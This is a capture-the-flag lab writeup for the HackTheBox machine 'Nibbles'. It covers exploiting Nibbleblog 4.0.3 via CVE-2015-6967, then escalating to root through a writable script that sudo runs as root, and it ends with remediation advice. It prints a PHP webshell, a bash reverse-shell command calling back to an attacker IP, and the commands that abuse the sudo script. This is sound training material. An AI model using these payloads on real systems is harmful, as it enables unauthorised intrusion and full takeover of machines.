# Nibbles — HTB Writeup

## Summary

Nibbles is an easy-rated Linux box that hammers home two very common real-world
mistakes: running an **outdated, vulnerable CMS**, and a **badly configured `sudo`
rule combined with a world-writable script**. There's nothing exotic here — the whole
box is about careful enumeration and chaining two ordinary misconfigurations into a
full compromise.

The web server hosts **Nibbleblog 4.0.3**, which is vulnerable to
**CVE-2015-6967** — an authenticated arbitrary file upload in the "My image" plugin
that gives us remote code execution as the `nibbler` user. From there, `sudo -l`
reveals that `nibbler` can run a shell script as **root** with no password, and that
same script is writable by us — so we simply append our own commands and escalate to
root.

**Attack path:** Nmap recon → find Nibbleblog on `/nibbleblog/` → leak admin username
from `users.xml` → guess/brute the password (`nibbles`) → CVE-2015-6967 image-upload
RCE → shell as `nibbler` → user flag → `sudo -l` → writable root-run
`monitor.sh` → root flag.

---

## Enumeration

### Nmap

As always, we begin with a service/version scan to see what the box exposes.

```bash
nmap -sC -sV -oN nmap/nibbles.txt 10.129.9.231
```

![[Pasted image 20260925234923.png]]

Typical findings for this box:

| Port | Service | Version        | Notes                              |
|------|---------|----------------|------------------------------------|
| 22   | SSH     | OpenSSH 7.2p2  | Ubuntu; not the intended entry     |
| 80   | HTTP    | Apache 2.4.18  | The real target — hosts the webapp |

With only SSH and HTTP open, and no credentials in hand, all our attention goes to
port 80.

### Web — port 80

Visiting the site in a browser just shows a plain "Hello world!" page — nothing
obviously interesting on the surface. On an easy box, a bare page like this is a strong
hint to **check the page source**, since the interesting content is often hidden in an
HTML comment.

![[Pasted image 20260925235028.png]]

Viewing the source reveals a comment pointing at a directory:

```html
<!-- /nibbleblog/ directory. Nothing interesting here! -->
```

That "nothing interesting here" is exactly where we want to look.

---

## Foothold — Nibbleblog 4.0.3 (CVE-2015-6967)

### Identifying the CMS

Browsing to `http://10.129.9.231/nibbleblog/` we land on a blog **powered by
Nibbleblog**, a lightweight PHP CMS that stores its data in flat XML files instead of a
database. That flat-file design is what makes the next step so easy.

### Directory / content enumeration

Knowing the product, we enumerate the Nibbleblog directory structure. Two approaches
combine well here:

**1. Check well-known Nibbleblog paths.** Because Nibbleblog keeps config and user data
in predictable XML files, we can go straight for them. The file
`nibbleblog/content/private/users.xml` leaks the **admin username** — a huge head start,
since it means we only need to figure out the password.

![[Pasted image 20260926000400.png]]

**2. Fuzz for hidden files/directories** with `ffuf` to map out the admin surface:

```bash
ffuf -u http://10.129.9.231/nibbleblog/FUZZ \
     -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

This turns up a number of interesting endpoints, most importantly **`admin.php`** — the
CMS login page — along with the `content/`, `plugins/`, and `themes/` directories.

![[Pasted image 20260926001023.png]]

### Getting valid credentials

We now have the admin **username** from `users.xml`, and we need the password. There's
no need for a heavy brute-force here — the classic easy-box trick is to try values
derived from the target itself. Testing the **name of the box, `nibbles`**, works:

```
Username: admin
Password: nibbles
```

That credential pair logs us into the admin dashboard. (If simple guesses hadn't worked,
the next step would have been a small password-list brute-force against `admin.php` —
but Nibbleblog has a **brute-force lockout** that temporarily blacklists your IP after
too many failed attempts, so guessing smart beats guessing hard here.)

### The vulnerability — CVE-2015-6967

Inside the admin panel we can confirm the exact version: **Nibbleblog 4.0.3**.

![[Pasted image 20260926001714.png]]

This version is vulnerable to **CVE-2015-6967**, an **authenticated arbitrary file
upload** in the **"My image" plugin**. When you upload an image through the plugin,
Nibbleblog does **not properly validate the file type or extension** — so instead of a
real image we can upload a **PHP webshell**. The uploaded file lands at a predictable
path:

```
http://10.129.9.231/nibbleblog/content/private/plugins/my_image/image.php
```

Because the upload requires being logged in, this is an *authenticated* RCE — which is
exactly why leaking the username and guessing the password mattered.

### Exploitation

There is a public **PoC on GitHub** for CVE-2015-6967 that automates the login + upload,
but the manual steps are straightforward:

1. Log into `admin.php` with `admin:nibbles`.
2. Go to **Plugins → My image → Configure**.
3. Upload a PHP payload (e.g. a simple command webshell) as the image.
4. Trigger it by browsing to the uploaded path.

A minimal webshell payload:

```php
<?php system($_REQUEST['cmd']); ?>
```

Then execute commands through it:

```bash
curl "http://10.129.9.231/nibbleblog/content/private/plugins/my_image/image.php?cmd=id"
```

To get an interactive shell, start a listener and fire a reverse shell through the
webshell:

```bash
# on our attacking machine
nc -lvnp 4444
```

```bash
# through the webshell (URL-encode as needed)
curl -G "http://10.129.9.231/nibbleblog/content/private/plugins/my_image/image.php" \
     --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.10.14.x/4444 0>&1'"
```

This lands us a shell as the **`nibbler`** user — the account the web server runs as.

### User flag

With a shell as `nibbler`, we grab the first flag from the home directory:

```bash
cat /home/nibbler/user.txt
```

---

## Privilege Escalation — writable root `sudo` script

### Enumerating sudo rights

The very first privesc check on any Linux box is what we're allowed to run as another
user. Running:

```bash
sudo -l
```

reveals that `nibbler` may run a specific script **as root, with no password required**:

![[Pasted image 20260926001909.png]]

```
User nibbler may run the following commands on Nibbles:
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
```

`NOPASSWD` means no credentials are needed, and the script lives under `nibbler`'s own
home directory — which we control.

### Preparing the target file

On a fresh compromise, the `personal/stuff/monitor.sh` path doesn't exist yet — the
script ships inside a zip archive. We first **unzip** `personal.zip` to create the
expected directory and file:

```bash
cd /home/nibbler
unzip personal.zip
```

Checking the permissions on the resulting script confirms the misconfiguration —
`monitor.sh` is **writable by us**:

![[Pasted image 20260926003250.png]]

### The attack

We have a script that:

1. We are allowed to run **as root** (from `sudo -l`), and
2. We are allowed to **write to** (from the file permissions).

That combination is game over. We simply **append our own commands** to the end of the
script and then run it via `sudo`. To grab the root flag directly:

```bash
echo 'cat /root/root.txt' >> /home/nibbler/personal/stuff/monitor.sh
sudo /home/nibbler/personal/stuff/monitor.sh
```

For a full **root shell** instead of just reading the flag, append a shell spawn:

```bash
echo 'bash -i' >> /home/nibbler/personal/stuff/monitor.sh
sudo /home/nibbler/personal/stuff/monitor.sh
# id -> uid=0(root)
```

### Root flag

Running the script as root prints the contents of `/root/root.txt` — **pwned**.

```bash
cat /root/root.txt
```

---

## Key Takeaways

- **Read the page source.** The entire foothold started from an HTML comment pointing
  at `/nibbleblog/`. On easy boxes the breadcrumb is often hidden in plain sight.
- **Flat-file CMSes leak easily.** Nibbleblog stores users in `users.xml`, handing us
  the admin username with a single request and turning the login into a
  password-only problem.
- **Guess smart before you brute-force.** The password was literally the box name
  (`nibbles`). Nibbleblog also blacklists your IP after repeated failures, so blind
  brute-forcing would have locked us out.
- **Authenticated RCE is still RCE.** CVE-2015-6967 abuses missing file-type validation
  in the "My image" plugin to upload a PHP shell to a predictable path.
- **`sudo` + writable script = instant root.** The privesc needed no exploit at all —
  just a `sudo -l` and a misconfigured, world-writable script that runs as root.

## Remediation Notes

- **Upgrade Nibbleblog** past 4.0.3 (or replace it) to close CVE-2015-6967, and
  configure the upload handler to validate MIME type and extension server-side.
- **Never leave data files web-accessible.** `content/private/users.xml` should not be
  reachable over HTTP; block direct access to the `content/` directory.
- **Use strong, non-guessable admin passwords** and don't derive them from the
  hostname/product name.
- **Fix the sudo rule.** Don't grant `NOPASSWD` on a script that lives in a
  user-writable location. If a script must run as root, store it in a root-owned,
  non-writable path (e.g. `/usr/local/sbin/`) with `root:root` ownership and `755`
  permissions.
